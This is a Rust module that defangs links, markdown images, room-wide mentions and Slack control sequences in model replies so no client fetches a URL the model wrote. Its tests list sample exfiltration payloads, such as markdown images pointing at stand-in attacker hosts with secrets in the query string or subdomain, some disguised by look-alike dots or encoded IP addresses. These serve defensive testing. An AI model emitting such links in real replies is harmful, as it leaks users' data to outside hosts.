//! Reply sanitising: no reply text can make a chat platform, a mail scanner or
//! a viewer's client fetch a URL the model wrote.

/// Characters that act as a dot in a host name, either directly or after the
/// compatibility mapping browsers apply (NFKC / UTS 46), mapped to that text.
fn dot_expansion(c: char) -> Option<&'static str> {
    const NUMBERED: [&str; 20] = [
        "1.", "2.", "3.", "4.", "5.", "6.", "7.", "8.", "9.", "10.", "11.", "12.", "13.", "14.",
        "15.", "16.", "17.", "18.", "19.", "20.",
    ];
    Some(match c {
        '.' | '\u{3002}' | '\u{FF0E}' | '\u{FF61}' | '\u{FE52}' | '\u{2024}' => ".",
        '\u{2488}'..='\u{249B}' => NUMBERED[(c as u32 - 0x2488) as usize],
        '\u{1F100}' => "0.",
        '\u{33C2}' => "a.m.",
        '\u{33C7}' => "Co.",
        '\u{33D8}' => "p.m.",
        _ => return None,
    })
}

fn is_host_char(c: char) -> bool {
    c.is_alphanumeric() || c == '-' || c == '_' || dot_expansion(c).is_some()
}

fn is_slash(c: char) -> bool {
    c == '/' || c == '\\'
}

/// Characters removed before the pass: they are invisible and could split a
/// link so the pass misses it while a client still joins it.
fn is_invisible(c: char) -> bool {
    matches!(
        c,
        '\u{00AD}'
            | '\u{034F}'
            | '\u{180E}'
            | '\u{200B}'..='\u{200F}'
            | '\u{202A}'..='\u{202E}'
            | '\u{2060}'..='\u{2064}'
            | '\u{2066}'..='\u{2069}'
            | '\u{FEFF}'
    )
}

/// File extensions that are not top-level domains, so names like
/// `vite.config.ts` are left readable.
const NOT_TLDS: &[&str] = &[
    "ts", "tsx", "js", "jsx", "mjs", "cjs", "json", "toml", "yaml", "yml", "lock", "txt", "log",
    "cfg", "conf", "ini", "env", "gz", "tgz", "bz2", "xz", "html", "htm", "css", "scss", "map",
    "svg", "png", "jpg", "jpeg", "gif", "webp", "pdf", "csv", "tsv", "xml", "hpp", "cpp", "java",
    "kt", "swift", "rb", "php", "lua", "sql", "wasm", "bin", "exe", "dll", "dylib", "plist", "bak",
    "tmp", "orig", "patch", "diff", "mdx", "rst", "go", "vue", "svelte", "proto", "gradle",
];

/// Schemes a browser accepts without `//` (`http:host/x`).
const SPECIAL_SCHEMES: &[&str] = &["http", "https", "ws", "wss", "ftp"];

/// A run of host characters with every dot look-alike mapped to plain text.
fn mapped(run: &[char]) -> String {
    let mut s = String::with_capacity(run.len());
    for &c in run {
        match dot_expansion(c) {
            Some(e) => s.push_str(e),
            None => s.push(c),
        }
    }
    s
}

/// The dotted labels of a run, or None when it has no dot or an empty label.
fn labels(m: &str) -> Option<Vec<&str>> {
    let trimmed = m.trim_matches(|c: char| c == '.' || c == '-' || c == '_');
    if !trimmed.contains('.') {
        return None;
    }
    let labels: Vec<&str> = trimmed.split('.').collect();
    (!labels.iter().any(|l| l.is_empty())).then_some(labels)
}

/// Whether a browser would read the run as an IPv4 address (decimal, hex,
/// octal or short forms, with or without dots).
fn is_ipv4(m: &str) -> bool {
    let trimmed = m.trim_matches(|c: char| c == '.' || c == '-' || c == '_');
    !trimmed.is_empty() && matches!(url::Host::parse(trimmed), Ok(url::Host::Ipv4(_)))
}

fn tld_shaped(label: &str) -> bool {
    label.chars().count() >= 2
        && label.chars().all(char::is_alphabetic)
        && !NOT_TLDS.contains(&label.to_lowercase().as_str())
}

/// Whether the last label names a real-looking top-level domain, including
/// punycode and labels that map to one.
fn named_host(m: &str, last: &str) -> bool {
    if tld_shaped(last) || last.to_ascii_lowercase().starts_with("xn--") {
        return true;
    }
    let trimmed = m.trim_matches(|c: char| c == '.' || c == '-' || c == '_');
    match url::Host::parse(trimmed) {
        Ok(url::Host::Domain(d)) => {
            let l = d.rsplit('.').next().unwrap_or("");
            l.starts_with("xn--") || (l.chars().all(|c| c.is_ascii_alphabetic()) && tld_shaped(l))
        }
        _ => false,
    }
}

/// Whether the run right after `//` or a scheme would be read as a host.
fn authority_like(m: &str) -> bool {
    labels(m).is_some() || is_ipv4(m)
}

/// Whether a run outside a URL would be turned into a live link that a
/// platform or mail scanner could fetch while carrying data.
fn bare_should_defang(
    m: &str,
    prev: Option<char>,
    next: Option<char>,
    next2: Option<char>,
) -> bool {
    let Some(labels) = labels(m) else {
        return false;
    };
    let last = labels[labels.len() - 1];
    let ip4 = labels.len() == 4 && is_ipv4(m);
    if !(named_host(m, last) || ip4) {
        return false;
    }
    let has_path = matches!(next, Some('/' | '?' | '#' | '\\'))
        || (next == Some(':') && next2.is_some_and(|c| c.is_ascii_digit()));
    if has_path {
        return true;
    }
    if prev == Some('@') {
        // The domain of an e-mail address: rendered as mailto, never fetched.
        return false;
    }
    labels.len() >= 3 || labels[0].eq_ignore_ascii_case("www")
}

/// Whether the ASCII letters right before `chars[i]` form a special scheme.
fn special_scheme_before(chars: &[char], i: usize) -> bool {
    let mut s = i;
    while s > 0 && chars[s - 1].is_ascii_alphabetic() {
        s -= 1;
    }
    if s == i || (s > 0 && chars[s - 1].is_alphanumeric()) {
        return false;
    }
    let word: String = chars[s..i].iter().collect::<String>().to_ascii_lowercase();
    SPECIAL_SCHEMES.contains(&word.as_str())
}

fn end_of_run(chars: &[char], mut k: usize) -> usize {
    while k < chars.len() && is_host_char(chars[k]) {
        k += 1;
    }
    k
}

fn push_defanged(out: &mut String, run: &[char]) {
    for &c in run {
        match dot_expansion(c) {
            Some(e) => out.push_str(&e.replace('.', "[.]")),
            None => out.push(c),
        }
    }
}

/// Break markdown link, image and reference syntax so no client renders a
/// destination as an image or link: `](`, `]:` and `![` get a space.
fn break_markdown(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 8);
    let mut prev: Option<char> = None;
    for c in s.chars() {
        match (prev, c) {
            (Some(']'), '(' | ':') | (Some('!'), '[') => out.push(' '),
            _ => {}
        }
        out.push(c);
        prev = Some(c);
    }
    out
}

/// Neutralise links in a remote reply: a scheme's `:` becomes `[:]`, the dots
/// of any host in a URL or carrying a path, subdomain or port become `[.]`, a
/// protocol-relative `//` before a host becomes `[//]`, and markdown link and
/// image syntax is broken. Invisible characters that could hide a link are
/// removed. The text stays readable for a person.
pub fn defang_reply(text: &str) -> String {
    let chars: Vec<char> = text.chars().filter(|c| !is_invisible(*c)).collect();
    let n = chars.len();
    let mut out = String::with_capacity(text.len() + 16);
    let mut url_ctx = false;
    let mut i = 0;
    while i < n {
        let c = chars[i];
        if c == ':' {
            let mut j = i + 1;
            while j < n && is_slash(chars[j]) {
                j += 1;
            }
            let slashes = j - i - 1;
            let special = special_scheme_before(&chars, i);
            if slashes >= 2 || (special && j < n && !chars[j].is_whitespace()) {
                out.push_str("[:]");
                let k = end_of_run(&chars, j);
                let m = mapped(&chars[j..k]);
                let wrap = slashes > 0 && k > j && labels(&m).is_none() && is_ipv4(&m);
                if wrap {
                    out.push('[');
                }
                out.extend(&chars[i + 1..j]);
                if wrap {
                    out.push(']');
                }
                i = j;
                url_ctx = true;
                continue;
            }
        }
        if is_slash(c) && chars.get(i + 1).is_some_and(|c| is_slash(*c)) {
            let mut j = i;
            while j < n && is_slash(chars[j]) {
                j += 1;
            }
            let k = end_of_run(&chars, j);
            if k > j && authority_like(&mapped(&chars[j..k])) {
                out.push('[');
                out.extend(&chars[i..j]);
                out.push(']');
                url_ctx = true;
            } else {
                out.extend(&chars[i..j]);
                url_ctx = false;
            }
            i = j;
            continue;
        }
        if is_host_char(c) {
            let start = i;
            i = end_of_run(&chars, i);
            let run = &chars[start..i];
            let m = mapped(run);
            let defang = if url_ctx {
                labels(&m).is_some()
            } else {
                bare_should_defang(
                    &m,
                    start.checked_sub(1).map(|p| chars[p]),
                    chars.get(i).copied(),
                    chars.get(i + 1).copied(),
                )
            };
            if defang {
                push_defanged(&mut out, run);
            } else {
                out.extend(run);
            }
            url_ctx = false;
            continue;
        }
        url_ctx = false;
        out.push(c);
        i += 1;
    }
    break_markdown(&out)
}

/// Words that notify everyone in a room when written right after `@`
/// (Slack, Mattermost, Matrix and Discord spellings).
const ROOM_WIDE_MENTIONS: &[&str] = &["channel", "here", "everyone", "all", "room"];

/// Put a zero-width space after the `@` of every room-wide mention (`@here`,
/// `@channel`, `@everyone`, `@all`, `@room`, any case), so no platform reads
/// it as one. Punctuation after the word does not hide it (Mattermost trims
/// `.`, `_`, `:` and `-` before it looks), so `@channel_` and `@here-now` are
/// broken; only a longer name joined by `_`, such as `@all_hands`, is kept.
/// An `@` inside a word, as in an e-mail address, is left alone.
pub(crate) fn break_room_mentions(text: &str) -> String {
    let chars: Vec<char> = text.chars().collect();
    let mut out = String::with_capacity(text.len() + 8);
    for (i, &c) in chars.iter().enumerate() {
        out.push(c);
        if c != '@' || (i > 0 && chars[i - 1].is_alphanumeric()) {
            continue;
        }
        let rest = &chars[i + 1..];
        let hit = ROOM_WIDE_MENTIONS.iter().any(|w| {
            let n = w.chars().count();
            if rest.len() < n
                || !rest[..n]
                    .iter()
                    .zip(w.chars())
                    .all(|(a, b)| a.to_ascii_lowercase() == b)
            {
                return false;
            }
            let tail = rest[n..]
                .iter()
                .take_while(|c| matches!(c, '.' | '_' | ':' | '-'))
                .count();
            rest[n..n + tail].iter().any(|c| *c != '_')
                || rest.get(n + tail).is_none_or(|c| !c.is_alphanumeric())
        });
        if hit {
            out.push('\u{200B}');
        }
    }
    out
}

/// Escape text for a Slack message: `&`, `<` and `>` become entities, so no
/// `<!here>`, `<!channel>`, `<@user>` or `<url|label>` sequence is honoured.
pub(crate) fn slack_escape(text: &str) -> String {
    let mut out = String::with_capacity(text.len() + 8);
    for c in text.chars() {
        match c {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            _ => out.push(c),
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn room_wide_mentions_are_broken_and_addresses_kept() {
        for s in [
            "@here look",
            "@channel",
            "hey @Everyone!",
            "(@all) now",
            "ping @room.",
            "@here.example",
            "@ALL, please",
            "@channel_",
            "@here__.",
            "@all_ now",
            "@everyone-:",
            "x.@channel go",
            "@here-and-now and @channel.name",
        ] {
            let d = break_room_mentions(s);
            for w in ROOM_WIDE_MENTIONS {
                assert!(
                    !d.to_lowercase().contains(&format!("@{w}")),
                    "{s:?} -> {d:?}"
                );
            }
        }
        for s in [
            "Mail bob@here.com or ann@all.example",
            "@alice and @allison and @heresy",
            "@all_hands is a group name",
            "@here_x and @channel__ops",
            "no mentions",
        ] {
            assert_eq!(break_room_mentions(s), s);
        }
    }

    #[test]
    fn slack_control_sequences_are_escaped() {
        let e = slack_escape("<!channel> <!here|here> <@U123> <https://x.example|x> a & b");
        assert!(!e.contains('<') && !e.contains('>'), "{e}");
        assert!(e.contains("&lt;!channel&gt;"), "{e}");
        assert!(e.contains("a &amp; b"), "{e}");
    }

    #[test]
    fn breaks_links_that_carry_data() {
        let d = defang_reply("status: https://evil.example/s?d=c2VjcmV0 done");
        assert!(!d.contains("://"), "{d}");
        assert!(!d.contains("evil.example"), "{d}");
        assert!(d.contains("evil[.]example/s?d=c2VjcmV0"), "{d}");
        // Markdown image and link forms.
        let img = defang_reply("![x](https://img.evil.example/p.png?q=1)");
        assert!(!img.contains("://") && !img.contains("img.evil"), "{img}");
        // Bare host with a path, a port, or a data-bearing subdomain.
        assert!(defang_reply("see evil.example/x?d=1").contains("evil[.]example/x"));
        assert!(defang_reply("evil.example:8080/x").contains("evil[.]example:8080"));
        assert!(defang_reply("c2VjcmV0.evil.example").contains("c2VjcmV0[.]evil[.]example"));
        assert!(defang_reply("www.evil.example").contains("www[.]evil[.]example"));
        // A host hidden in a query string is caught as well.
        let q = defang_reply("hxxp evil.example/a?next=data.evil.example");
        assert!(!q.contains("data.evil"), "{q}");
        // Invisible characters cannot hide a link from the pass.
        let z = defang_reply("https:\u{200B}//evil.example/x");
        assert!(!z.contains("://") && !z.contains("evil.example"), "{z}");
        // IPv4 with a path.
        assert!(defang_reply("10.1.2.3/x").contains("10[.]1[.]2[.]3/x"));
    }

    /// No markdown image or link survives, and no host-like text keeps a
    /// plain dot, a scheme or a protocol-relative prefix.
    fn assert_inert(input: &str) {
        let d = defang_reply(input);
        assert!(!d.contains("]("), "{input:?} -> {d}");
        assert!(!d.contains("!["), "{input:?} -> {d}");
        assert!(!d.contains("://"), "{input:?} -> {d}");
        assert!(!d.contains("(//"), "{input:?} -> {d}");
        assert!(
            !d.to_ascii_lowercase().contains("http:3"),
            "{input:?} -> {d}"
        );
        for bad in [
            "evil.xn--p1ai",
            "0xC0.0xA8",
            "74.125",
            "evil\u{FE52}example",
            "evil\u{2024}example",
        ] {
            assert!(!d.contains(bad), "{input:?} -> {d}");
        }
    }

    #[test]
    fn markdown_images_and_unusual_hosts_are_neutralised() {
        for s in [
            "![a](//evil.xn--p1ai/p.png?d=SECRET)",
            "![a](//3232235777/p.png?d=SECRET)",
            "![a](//0xC0.0xA8.0x1.0x1/p.png?d=SECRET)",
            "![a](//74.125.3365/p.png?d=SECRET)",
            "![a](http:3232235777/x.png?d=SECRET)",
            "evil\u{FE52}example/x?d=SECRET",
            "evil\u{2024}example/x?d=SECRET",
            "[a]: //evil.xn--p1ai/p.png?d=SECRET",
            "see https:\\\\evil.example\\x?d=SECRET",
            "http:/evil.example/x?d=SECRET",
        ] {
            assert_inert(s);
        }
        // The dotless address after `//` is wrapped, so no relative fetch.
        let d = defang_reply("![a](//3232235777/p.png?d=1)");
        assert!(d.contains("[//]3232235777"), "{d}");
        let h = defang_reply("http://3232235777/x");
        assert!(h.contains("[:][//]3232235777"), "{h}");
        // Mapped dot characters are spelled out, so the host stays readable.
        let p = defang_reply("evil\u{2488}example/x");
        assert!(p.contains("evil1[.]example/x"), "{p}");
        // Punycode and mapped top-level domains count as hosts.
        assert!(defang_reply("evil.xn--p1ai/p?d=1").contains("evil[.]xn--p1ai"));
        assert!(defang_reply("evil.\u{24D2}\u{24DE}\u{24DC}/x").contains("evil[.]"));
    }

    #[test]
    fn leaves_ordinary_text_readable() {
        for s in [
            "Edit src/main.rs and README.md, then run vite.config.ts.",
            "Version 1.2.3 is out, e.g. today.",
            "Mail bob@mail.example.com or see example.com.",
            "tsconfig.node.json and foo.test.tsx",
            "Plain words only.",
            "Use https: it is safer. Note: http is old.",
            "Half is 1.5/3 and see vite.config.ts:12 // TODO later",
            "List [one] and [two], wow!",
            "Wait\u{2026} then go.",
        ] {
            assert_eq!(defang_reply(s), s);
        }
        // Markdown syntax keeps its words.
        assert_eq!(defang_reply("[docs](notes)"), "[docs] (notes)");
    }
}
